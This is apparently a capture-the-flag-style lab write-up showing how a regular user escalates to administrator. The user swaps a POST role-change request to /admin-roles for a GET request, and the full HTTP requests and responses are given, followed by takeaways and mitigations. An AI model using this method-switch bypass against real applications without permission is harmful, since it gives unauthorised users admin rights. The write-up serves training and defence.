# Lab: Method-based access control can be circumvented

## Lab Description

This lab implements access controls partly based on the HTTP method used in requests.

The objective is to log in as `wiener` and exploit the flawed access control mechanism to promote the account to administrator.


## Step 1: Inspecting the Administrator Account

I logged in using the provided administrator credentials:

- **Username:** `administrator`
- **Password:** `admin`

After successful authentication, I accessed the admin panel.

The panel provides user management functionality, including:

- Upgrade user
- Downgrade user

These options indicate that the application allows administrators to modify user privileges.

**Screenshot:**

![Administrator panel](images/01_administrator_panel.png)


## Step 2: Inspecting the Upgrade User Request

While logged in as the administrator, I selected the upgrade option for the `wiener` account and intercepted the request using Burp Suite.

The application sent the following request:

```http
POST /admin-roles HTTP/2
Host: <LAB-HOST>
Cookie: session=[REDACTED]
Content-Type: application/x-www-form-urlencoded

username=wiener&action=upgrade
```

The server responded with:

```http
HTTP/2 302 Found
Location: /admin
```

This revealed that user privilege changes are handled through the `/admin-roles` endpoint using a POST request.

**Screenshot:**

![Upgrade request](images/02_upgrade_user_request.png)


## Step 3: Restoring the Original User Role

After inspecting the upgrade request, I used the administrator account to downgrade `wiener` back to a regular user.

The application sent the following request:

```http id="n2k4pv"
POST /admin-roles HTTP/2
Host: <LAB-HOST>
Cookie: session=[REDACTED]
Content-Type: application/x-www-form-urlencoded

username=wiener&action=downgrade
```

The server responded with:

```http id="q7v4jc"
HTTP/2 302 Found
Location: /admin
```

This confirmed that both privilege modification operations use the same endpoint and HTTP method, with the `action` parameter determining the requested operation.

**Screenshot:**

![Downgrade request](images/03_downgrade_user_request.png)


## Step 4: Testing Admin Panel Access as a Regular User

After logging in with the `wiener` account, I attempted to access `/admin` directly.

The server returned:

```http
HTTP/2 401 Unauthorized
```

The response body contained the following message:

```text
Admin interface only available if logged in as an administrator
```

This confirmed that a regular user cannot access the admin panel through a direct request.

**Screenshot:**

![Wiener admin access denied](images/04_wiener_admin_access_denied.png)


## Step 5: Testing the HTTP Method Restriction

While authenticated as the regular user `wiener`, I attempted to perform the same privilege upgrade operation using a GET request instead of POST.

I sent the following request through Burp Suite Repeater:

```http
GET /admin-roles?username=wiener&action=upgrade HTTP/2
Host: <LAB-HOST>
Cookie: session=[REDACTED]
```

The server responded with:

```http
HTTP/2 302 Found
Location: /admin
```

Unlike the original POST request, this GET request was sent using a regular user's session.

The response suggested that the application accepted the request, but further verification was required to confirm whether the privilege change had actually occurred.

**Screenshot:**

![GET method privilege upgrade request](images/05_get_upgrade_request.png)


## Step 6: Verifying the Privilege Escalation

After sending the GET request to `/admin-roles`, I accessed the admin panel again using the same `wiener` session.

The server returned:

```http
HTTP/2 200 OK
```

The admin panel displayed the following user roles:

```html
<option value='carlos'>carlos (NORMAL)</option>
<option value='administrator'>administrator (ADMIN)</option>
<option value='wiener'>wiener (ADMIN)</option>
```

The `wiener (ADMIN)` entry confirmed that the privilege escalation was successful.

The lab status also changed to **Solved**.

**Screenshot:**

![Successful privilege escalation](images/06_privilege_escalation_verified.png)

---

## Conclusion

This lab demonstrated a method-based access control vulnerability that allowed a regular user to escalate their privileges to administrator.

The application used the POST method for administrative role changes. However, the same endpoint also accepted GET requests without properly enforcing the required authorization checks.

By changing the HTTP method from POST to GET and sending the request using the regular user's session, I successfully promoted the `wiener` account to administrator.

### Key Takeaways

- HTTP methods must not be treated as an authorization mechanism.
- Access control must be enforced independently of the HTTP method.
- Sensitive administrative endpoints must verify the user's privileges on every request.
- A successful HTTP response does not automatically prove an operation succeeded; the resulting application state must also be verified.

### Recommended Mitigations

- Enforce server-side authorization checks for every administrative operation.
- Apply the same authorization requirements to all supported HTTP methods.
- Restrict role modification operations to authorized administrators.
- Reject unsupported HTTP methods where appropriate.
- Verify authorization before executing sensitive state-changing operations.